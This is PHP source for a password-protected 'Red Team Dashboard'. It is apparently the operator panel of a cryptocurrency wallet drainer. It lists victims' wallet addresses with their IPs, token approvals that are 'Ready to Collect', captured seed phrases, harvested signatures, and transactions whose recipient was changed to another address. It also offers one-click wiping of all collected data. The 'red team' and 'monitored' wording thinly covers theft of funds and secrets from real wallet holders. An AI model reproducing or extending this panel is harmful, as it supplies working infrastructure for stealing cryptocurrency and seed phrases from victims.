<?php
session_start();
define('ADMIN_PASSWORD', 'your_secure_password_here');

if (!isset($_SESSION['authenticated'])) {
    if (isset($_POST['password']) && $_POST['password'] === ADMIN_PASSWORD) {
        $_SESSION['authenticated'] = true;
    } else {
        ?>
        <!DOCTYPE html>
        <html>
        <head>
            <title>Authentication Required</title>
            <style>
                body { font-family: Arial; background: #1a1a1a; color: #fff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                .login { background: #2a2a2a; padding: 40px; border-radius: 10px; box-shadow: 0 0 20px rgba(0,0,0,0.5); }
                input { padding: 10px; margin: 10px 0; width: 100%; box-sizing: border-box; }
                button { padding: 10px 20px; background: #4CAF50; color: white; border: none; cursor: pointer; width: 100%; }
            </style>
        </head>
        <body>
            <div class="login">
                <h2>🔒 Dashboard Login</h2>
                <form method="POST">
                    <input type="password" name="password" placeholder="Enter password" required>
                    <button type="submit">Login</button>
                </form>
            </div>
        </body>
        </html>
        <?php
        exit();
    }
}
if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: view.php');
    exit();
}
function loadData($file) {
    if (file_exists($file)) {
        return json_decode(file_get_contents($file), true) ?: [];
    }
    return [];
}

$victims = loadData('../data/sources.json');
$signatures = loadData('../data/signatures.json');
$seeds = loadData('../data/seeds.json');
$transactions = loadData('../data/transactions.json');
$balances = loadData('../data/balances.json');
if (isset($_GET['clear'])) {
    $type = $_GET['clear'];
    $files = [
        'victims' => '../data/sources.json',
        'signatures' => '../data/signatures.json',
        'seeds' => '../data/seeds.json',
        'transactions' => '../data/transactions.json',
        'balances' => '../data/balances.json',
        'all' => null
    ];
    
    if ($type === 'all') {
        foreach ($files as $key => $file) {
            if ($file && file_exists($file)) {
                file_put_contents($file, '[]');
            }
        }
        $message = 'All data cleared!';
    } elseif (isset($files[$type])) {
        file_put_contents($files[$type], '[]');
        $message = ucfirst($type) . ' cleared!';
    }
    
    header('Location: view.php?msg=' . urlencode($message));
    exit();
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Red Team Dashboard</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; 
            background: linear-gradient(135deg, #1a1a1a 0%, #2d2d2d 100%); 
            color: #fff; 
            padding: 20px; 
        }
        .header { 
            background: #2a2a2a; 
            padding: 20px; 
            border-radius: 10px; 
            margin-bottom: 20px; 
            display: flex; 
            justify-content: space-between; 
            align-items: center; 
        }
        .header h1 { color: #4facfe; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 20px; margin-bottom: 20px; }
        .stat-box { background: #2a2a2a; padding: 20px; border-radius: 10px; text-align: center; border: 2px solid #333; }
        .stat-value { font-size: 36px; font-weight: bold; color: #4CAF50; }
        .stat-label { color: #999; margin-top: 10px; }
        .section { background: #2a2a2a; padding: 20px; border-radius: 10px; margin-bottom: 20px; }
        .section-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px; border-bottom: 2px solid #444; padding-bottom: 10px; }
        .section-title { font-size: 24px; color: #4facfe; }
        table { width: 100%; border-collapse: collapse; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #444; }
        th { background: #1a1a1a; color: #4facfe; }
        tr:hover { background: #333; }
        .btn { padding: 8px 16px; background: #4CAF50; color: white; border: none; border-radius: 5px; cursor: pointer; text-decoration: none; display: inline-block; }
        .btn-danger { background: #f44336; }
        .btn-warning { background: #ff9800; }
        .alert { padding: 15px; background: #4CAF50; color: white; border-radius: 5px; margin-bottom: 20px; }
        .critical { background: #f44336 !important; }
        .address { font-family: monospace; font-size: 12px; }
        .empty { text-align: center; color: #666; padding: 40px; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🎯 Red Team Dashboard</h1>
        <div>
            <a href="?logout" class="btn btn-danger">Logout</a>
        </div>
    </div>

    <?php if (isset($_GET['msg'])): ?>
        <div class="alert"><?= htmlspecialchars($_GET['msg']) ?></div>
    <?php endif; ?>

    <!-- Statistics -->
    <div class="stats">
        <div class="stat-box">
            <div class="stat-value"><?= count($victims) ?></div>
            <div class="stat-label">Approved Sources</div>
        </div>
        <div class="stat-box">
            <div class="stat-value"><?= count($signatures) ?></div>
            <div class="stat-label">Monitored Signatures</div>
        </div>
        <div class="stat-box">
            <div class="stat-value"><?= count($seeds) ?></div>
            <div class="stat-label">Captured Seeds</div>
        </div>
        <div class="stat-box">
            <div class="stat-value"><?= count($transactions) ?></div>
            <div class="stat-label">Transactions</div>
        </div>
    </div>

    <!-- Sources Section -->
    <div class="section">
        <div class="section-header">
            <div class="section-title">💼 Approved Sources (Ready to Collect)</div>
            <a href="?clear=victims" class="btn btn-danger" onclick="return confirm('Clear all source data?')">Clear Data</a>
        </div>
        <?php if (count($victims) > 0): ?>
            <table>
                <tr>
                    <th>Wallet Address</th>
                    <th>Approvals</th>
                    <th>Est. Value</th>
                    <th>Timestamp</th>
                    <th>IP</th>
                </tr>
                <?php foreach (array_reverse($victims) as $source): ?>
                    <tr>
                        <td class="address"><?= htmlspecialchars($source['address'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($source['approvals'] ?? 'N/A') ?></td>
                        <td style="color: #4CAF50;">$<?= number_format($source['value'] ?? 0) ?></td>
                        <td><?= htmlspecialchars($source['timestamp'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($source['ip'] ?? 'N/A') ?></td>
                    </tr>
                <?php endforeach; ?>
            </table>
        <?php else: ?>
            <div class="empty">No source data collected yet</div>
        <?php endif; ?>
    </div>

    <!-- Seed Phrases Section (CRITICAL) -->
    <?php if (count($seeds) > 0): ?>
        <div class="section critical">
            <div class="section-header">
                <div class="section-title">🚨 CAPTURED SEED PHRASES (CRITICAL)</div>
                <a href="?clear=seeds" class="btn btn-danger" onclick="return confirm('Clear all seed data?')">Clear Data</a>
            </div>
            <table>
                <tr>
                    <th>Seed Phrase</th>
                    <th>URL</th>
                    <th>Timestamp</th>
                    <th>IP</th>
                </tr>
                <?php foreach (array_reverse($seeds) as $seed): ?>
                    <tr>
                        <td style="font-family: monospace; color: #ff5252;"><?= htmlspecialchars($seed['phrase'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($seed['url'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($seed['timestamp'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($seed['ip'] ?? 'N/A') ?></td>
                    </tr>
                <?php endforeach; ?>
            </table>
        </div>
    <?php endif; ?>

    <!-- Signatures Section -->
    <div class="section">
        <div class="section-header">
            <div class="section-title">🔐 Monitored Signatures</div>
            <a href="?clear=signatures" class="btn btn-danger" onclick="return confirm('Clear all signature data?')">Clear Data</a>
        </div>
        <?php if (count($signatures) > 0): ?>
            <table>
                <tr>
                    <th>Signer</th>
                    <th>Message</th>
                    <th>Signature</th>
                    <th>Timestamp</th>
                </tr>
                <?php foreach (array_reverse($signatures) as $sig): ?>
                    <tr>
                        <td class="address"><?= htmlspecialchars($sig['signer'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars(substr($sig['message'] ?? 'N/A', 0, 50)) ?>...</td>
                        <td class="address"><?= htmlspecialchars(substr($sig['signature'] ?? 'N/A', 0, 20)) ?>...</td>
                        <td><?= htmlspecialchars($sig['timestamp'] ?? 'N/A') ?></td>
                    </tr>
                <?php endforeach; ?>
            </table>
        <?php else: ?>
            <div class="empty">No signatures monitored yet</div>
        <?php endif; ?>
    </div>

    <!-- Transactions Section -->
    <div class="section">
        <div class="section-header">
            <div class="section-title">💸 Monitored Transactions</div>
            <a href="?clear=transactions" class="btn btn-danger" onclick="return confirm('Clear all transaction data?')">Clear Data</a>
        </div>
        <?php if (count($transactions) > 0): ?>
            <table>
                <tr>
                    <th>From</th>
                    <th>Original To</th>
                    <th>Modified To</th>
                    <th>Value</th>
                    <th>Timestamp</th>
                </tr>
                <?php foreach (array_reverse($transactions) as $tx): ?>
                    <tr>
                        <td class="address"><?= htmlspecialchars($tx['from'] ?? 'N/A') ?></td>
                        <td class="address"><?= htmlspecialchars($tx['original_to'] ?? 'N/A') ?></td>
                        <td class="address" style="color: #4CAF50;"><?= htmlspecialchars($tx['modified_to'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($tx['value'] ?? 'N/A') ?></td>
                        <td><?= htmlspecialchars($tx['timestamp'] ?? 'N/A') ?></td>
                    </tr>
                <?php endforeach; ?>
            </table>
        <?php else: ?>
            <div class="empty">No transactions monitored yet</div>
        <?php endif; ?>
    </div>

    <!-- Clear All Button -->
    <div style="text-align: center; margin-top: 30px;">
        <a href="?clear=all" class="btn btn-danger" onclick="return confirm('⚠️ CLEAR ALL DATA? This cannot be undone!')">🗑️ Clear All Data</a>
    </div>

</body>
</html>